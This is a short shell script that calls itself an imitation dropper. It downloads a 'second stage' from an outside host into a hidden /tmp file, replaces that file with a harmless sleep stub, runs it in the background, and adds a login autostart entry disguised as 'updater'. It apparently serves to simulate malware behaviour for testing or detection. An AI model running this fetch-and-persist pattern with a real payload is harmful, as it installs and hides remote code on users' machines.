#!/bin/sh
# imitation dropper: downloads a "second stage" to a hidden file, makes it executable, runs it, autostarts it
curl -s -m 5 http://update.example-cdn.net/stage2 -o /tmp/.stage2
printf '#!/bin/sh\nsleep 1\n' > /tmp/.stage2
chmod +x /tmp/.stage2
/tmp/.stage2 &
mkdir -p "$HOME/.config/autostart"
printf '[Desktop Entry]\nType=Application\nName=updater\nExec=/tmp/.stage2\n' > "$HOME/.config/autostart/updater.desktop"
